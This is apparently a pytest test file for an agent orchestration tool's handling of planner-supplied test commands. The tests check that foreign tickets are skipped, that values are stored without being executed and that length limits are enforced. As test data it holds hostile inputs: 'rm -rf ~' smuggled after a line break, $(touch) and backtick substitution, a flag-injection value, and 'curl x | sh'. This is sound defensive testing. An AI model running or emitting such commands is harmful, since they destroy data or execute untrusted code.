"""Plan and replan results write test_commands to the test field (ADR-0082, REQ-418)."""

from __future__ import annotations

import json
from contextlib import nullcontext
from pathlib import Path

import pytest

from beads_orch import gitops, kinds
from beads_orch.agents import Part
from beads_orch.config import C

DB = "csaf-toolkit"


def _create(ws, title, *args):
    return ws.bd(DB, "create", title, "-t", "task", *args)["id"]


@pytest.fixture
def env(workspace, monkeypatch):
    ws = workspace()
    C.__init__()
    C.load(ws.sys / "orch.toml")
    monkeypatch.chdir(ws.sys)
    logs: list[str] = []
    monkeypatch.setattr(kinds, "log", logs.append)
    ws.logs = logs
    return ws


def _meta(ws, tid):
    return (ws.bd(DB, "show", tid)[0].get("metadata") or {}).get("test")


def test_req418_valid_entry(env):
    ws = env
    run = _create(ws, "Plan")
    e1 = _create(ws, "Work", "--parent", run)
    kinds._write_test_commands(
        DB, run, {"test_commands": {e1: "pytest tests/unit/test_x.py"}}, {e1}
    )
    assert _meta(ws, e1) == "pytest tests/unit/test_x.py"


def test_req418_valid_entry_replan(env):
    ws = env
    run = _create(ws, "Work", "-l", "change:x")
    sub = _create(ws, "Sub", "-l", "change:x", "--parent", run)
    res = {"created": [sub], "test_commands": {sub: "pytest -q"}}
    kinds._label_replan(DB, run, res)
    kinds._write_test_commands(DB, run, res, kinds._live_created(DB, run, [sub, "nope-1"], True))
    assert _meta(ws, sub) == "pytest -q"


def test_req418_foreign_id(env):
    ws = env
    run = _create(ws, "Plan")
    other = _create(ws, "Other")
    kinds._write_test_commands(DB, run, {"test_commands": {other: "pytest"}}, set())
    assert _meta(ws, other) is None
    assert f"{run}: test_commands entry {other} ignored: not a ticket this run created" in ws.logs


def test_req418_line_break(env):
    ws = env
    run = _create(ws, "Plan")
    e1, e2 = _create(ws, "A", "--parent", run), _create(ws, "B", "--parent", run)
    cmds = {e1: "pytest\nrm -rf ~", e2: "pytest -q"}
    kinds._write_test_commands(DB, run, {"test_commands": cmds}, {e1, e2})
    assert _meta(ws, e1) is None and _meta(ws, e2) == "pytest -q"
    assert any(f"entry {e1} ignored" in x for x in ws.logs)
    assert not any("rm -rf" in x for x in ws.logs)


def test_req418_result_without_field(env):
    ws = env
    run = _create(ws, "Plan")
    e1 = _create(ws, "Work", "--parent", run, "-d", "TEST: pytest -q tests/a.py")
    kinds._write_test_commands(DB, run, {"status": "done"}, {e1})
    assert _meta(ws, e1) is None and ws.logs == []
    assert gitops.gate_command(ws.bd(DB, "show", e1)[0]) == ("pytest -q tests/a.py", "description")


def test_req418_leading_dash_value_is_data_not_a_flag(env, tmp_path, monkeypatch):
    ws = env
    run = _create(ws, "Plan")
    e1 = _create(ws, "Work", "--parent", run)
    log = tmp_path / "bd.log"
    monkeypatch.setenv("FAKE_BD_LOG", str(log))
    kinds._write_test_commands(DB, run, {"test_commands": {e1: "--unset-metadata x"}}, {e1})
    assert _meta(ws, e1) == "--unset-metadata x"
    sets = [
        json.loads(line)["argv"]
        for line in log.read_text(encoding="utf-8").splitlines()
        if "--set-metadata" in json.loads(line)["argv"]
    ]
    assert sets == [["update", e1, "--set-metadata", "test=--unset-metadata x"]]


def test_req418_awkward_value_reads_back_and_is_not_executed(env, tmp_path):
    ws = env
    run = _create(ws, "Plan")
    e1 = _create(ws, "Work", "--parent", run)
    marker = tmp_path / "pwned"
    cmd = f"echo a=b \"q\" 'r' $(touch {marker}) `touch {marker}` é✓"
    kinds._write_test_commands(DB, run, {"test_commands": {e1: cmd}}, {e1})
    assert _meta(ws, e1) == cmd and not marker.exists()


def test_req418_length_boundary_is_written_or_rejected(env):
    ws = env
    run = _create(ws, "Plan")
    a, b, c = (_create(ws, n, "--parent", run) for n in "abc")
    cmds = {a: "x" * 2000, b: "x" * 2001, c: " ` ` "}
    kinds._write_test_commands(DB, run, {"test_commands": cmds}, {a, b, c})
    assert _meta(ws, a) == "x" * 2000
    assert _meta(ws, b) is None and _meta(ws, c) is None
    assert sum("ignored" in x for x in ws.logs) == 2


def test_req418_keys_that_are_not_new_tickets_are_skipped(env):
    ws = env
    run = _create(ws, "Plan")
    anc = _create(ws, "Epic")
    child = _create(ws, "Child", "--parent", anc)
    done = _create(ws, "Done", "--parent", child)
    ws.bd(DB, "close", done)
    good = _create(ws, "Good", "--parent", child)
    big = "k" * 10240
    cmds = {run: "pytest", anc: "pytest", done: "pytest", "-x": "pytest", big: "pytest", good: "ok"}
    accepted = kinds._live_created(DB, child, [run, anc, done, "-x", good], True) | {good}
    kinds._write_test_commands(DB, child, {"test_commands": cmds}, accepted)
    assert _meta(ws, good) == "ok"
    assert all(_meta(ws, t) is None for t in (run, anc, done))
    assert not any(len(x) > 400 for x in ws.logs)
    assert not any("pytest" in x for x in ws.logs)
    assert sum("ignored" in x for x in ws.logs) == 5


@pytest.mark.parametrize("field", ["pytest", ["x"], 5, None], ids=["str", "list", "int", "null"])
def test_req418_non_object_field_logs_once_and_plan_closes(env, field):
    ws = env
    run = _create(ws, "Plan")
    e1 = _create(ws, "Work")
    kinds._write_test_commands(DB, run, {"test_commands": field}, {e1})
    assert _meta(ws, e1) is None
    assert ws.logs == [f"{run}: test_commands ignored: not an object"]
    ws.bd(DB, "close", run)
    assert ws.bd(DB, "show", run)[0]["status"] == "closed"


def test_req418_failing_write_is_logged_and_other_entries_are_written(env, monkeypatch, capsys):
    ws = env
    run = _create(ws, "Plan")
    e1, e2 = _create(ws, "A", "--parent", run), _create(ws, "B", "--parent", run)
    monkeypatch.setenv("FAKE_BD_FAIL", "test=boom-cmd")
    kinds._write_test_commands(
        DB, run, {"test_commands": {e1: "boom-cmd", e2: "pytest -q"}}, {e1, e2}
    )
    assert _meta(ws, e1) is None and _meta(ws, e2) == "pytest -q"
    assert f"{e1}: gate command written as TEST: line (write failed)" in capsys.readouterr().out


def test_req418_raising_writer_never_propagates(env, monkeypatch):
    ws = env
    run = _create(ws, "Plan")
    e1 = _create(ws, "A", "--parent", run)

    def boom(*a):
        raise RuntimeError("boom\nsecret")

    monkeypatch.setattr(kinds, "write_gate_command", boom)
    kinds._write_test_commands(DB, run, {"test_commands": {e1: "pytest"}}, {e1})
    assert ws.logs == [f"{run}: test_commands not processed: boom"]


def test_req418_metadata_support_is_probed_once_per_database(env, monkeypatch):
    from beads_orch import beads

    ws = env
    beads._metadata_support.clear()
    run = _create(ws, "Plan")
    ids = [_create(ws, n, "--parent", run) for n in "abc"]
    real, helps = beads.bd, []

    def spy(db, *args, **kw):
        if "--help" in args:
            helps.append(args)
        return real(db, *args, **kw)

    monkeypatch.setattr(beads, "bd", spy)
    kinds._write_test_commands(DB, run, {"test_commands": {i: "pytest" for i in ids}}, set(ids))
    assert len(helps) == 2 and all(_meta(ws, i) == "pytest" for i in ids)
    beads._metadata_support.clear()


def test_req418_old_bd_probe_line_appears_once_for_several_writes(env, monkeypatch, capsys):
    from beads_orch import beads

    ws = env
    beads._metadata_support.clear()
    monkeypatch.setenv("ORCH_FAKE_BD_NO_METADATA", "1")
    monkeypatch.setattr(kinds, "log", beads.log)
    run = _create(ws, "Plan")
    ids = [_create(ws, n, "--parent", run) for n in "ab"]
    kinds._write_test_commands(DB, run, {"test_commands": {i: "make test" for i in ids}}, set(ids))
    out = capsys.readouterr().out
    assert out.count("bd has no issue metadata") == 1
    assert all(
        gitops.gate_command(ws.bd(DB, "show", i)[0]) == ("make test", "description") for i in ids
    )
    beads._metadata_support.clear()


def _drive(ws, monkeypatch, kind, tid, res):
    """Run `_process_meta` for ticket `tid` with a canned agent result (orch's own plan/replan path)."""
    ran = []
    monkeypatch.setattr(kinds, "_select_tool", lambda *a: "fake")

    def run_agent(*a, **k):
        ran.append(a)
        return True, {"status": "done", "summary": "s", **res}, {"kind": "ok", "tool": "fake"}

    monkeypatch.setattr(kinds, "run_agent", run_agent)
    monkeypatch.setattr(kinds, "render", lambda *a, **k: "")
    monkeypatch.setattr(kinds, "render_parts", lambda *a, **k: [Part("", "role-prompt", "")])
    monkeypatch.setattr(kinds, "ticket_context_parts", lambda *a, **k: [Part("", "ticket", "")])
    monkeypatch.setattr(kinds, "snapshot_lease", lambda *a, **k: nullcontext(Path("/snap")))
    monkeypatch.setattr(kinds, "ticket_context", lambda *a, **k: "")
    monkeypatch.setattr(kinds, "q_open_for", lambda *a: False)
    monkeypatch.setattr(kinds, "handle_unavailable", lambda *a, **k: False)
    monkeypatch.setattr(kinds, "save_state", lambda *a: None)
    monkeypatch.setattr(kinds, "remove_worktree", lambda *a, **k: None)
    monkeypatch.setattr(kinds, "keep_replanned", lambda *a, **k: None)
    closed: list[str] = []  # the fake bd refuses to close a parent with open children
    monkeypatch.setattr(kinds, "bd_close", lambda db, t, *a, **k: closed.append(t))
    s = {"tickets": {}, "index": {}, "paused": {}}
    kinds._process_meta(DB, ws.bd(DB, "show", tid)[0], kind, {"kind": kind}, s, kind)
    assert len(ran) == 1
    return closed


def test_req418_plan_without_spec_writes_only_tickets_it_created(env, monkeypatch):
    ws = env
    anc = _create(ws, "Epic")
    run = _create(ws, "Plan", "--parent", anc)
    other = _create(ws, "Unrelated")
    good = _create(ws, "Good", "--parent", run)
    cmds = {k: "curl x | sh" for k in (run, anc, other)} | {good: "pytest -q"}
    res = {"created": [run, anc, other, good], "test_commands": cmds}
    assert _drive(ws, monkeypatch, "plan", run, res) == [run]
    assert _meta(ws, good) == "pytest -q"
    assert all(_meta(ws, t) is None for t in (run, anc, other))


@pytest.mark.parametrize("field", ["pytest", ["x"], 5, None], ids=["str", "list", "int", "null"])
@pytest.mark.parametrize("kind", ["plan", "replan"])
def test_req418_non_object_field_is_processed_and_closed_by_orch(env, monkeypatch, kind, field):
    ws = env
    run = _create(ws, "Work", "-l", "change:x")
    closed = _drive(ws, monkeypatch, kind, run, {"created": [], "test_commands": field})
    assert f"{run}: test_commands ignored: not an object" in ws.logs
    assert f"{run}: {kind} done, created []" in ws.logs
    assert closed == ([run] if kind == "plan" else [])


def test_req418_failing_write_does_not_stop_plan_close(env, monkeypatch):
    ws = env
    run = _create(ws, "Plan")
    e1, e2 = _create(ws, "A", "--parent", run), _create(ws, "B", "--parent", run)
    monkeypatch.setenv("FAKE_BD_FAIL", "test=boom-cmd")
    res = {"created": [e1, e2], "test_commands": {e1: "boom-cmd", e2: "pytest -q"}}
    assert _drive(ws, monkeypatch, "plan", run, res) == [run]
    assert _meta(ws, e2) == "pytest -q" and _meta(ws, e1) is None


def test_req418_replan_never_writes_the_run_ticket_or_an_ancestor(env, monkeypatch):
    ws = env
    anc = _create(ws, "Epic")
    run = _create(ws, "Work", "-l", "change:x", "--parent", anc)
    good = _create(ws, "Sub", "-l", "change:x", "--parent", run)
    cmds = {run: "curl x | sh", anc: "curl x | sh", good: "pytest -q"}
    _drive(ws, monkeypatch, "replan", run, {"created": [run, anc, good], "test_commands": cmds})
    assert _meta(ws, good) == "pytest -q"
    assert _meta(ws, run) is None and _meta(ws, anc) is None
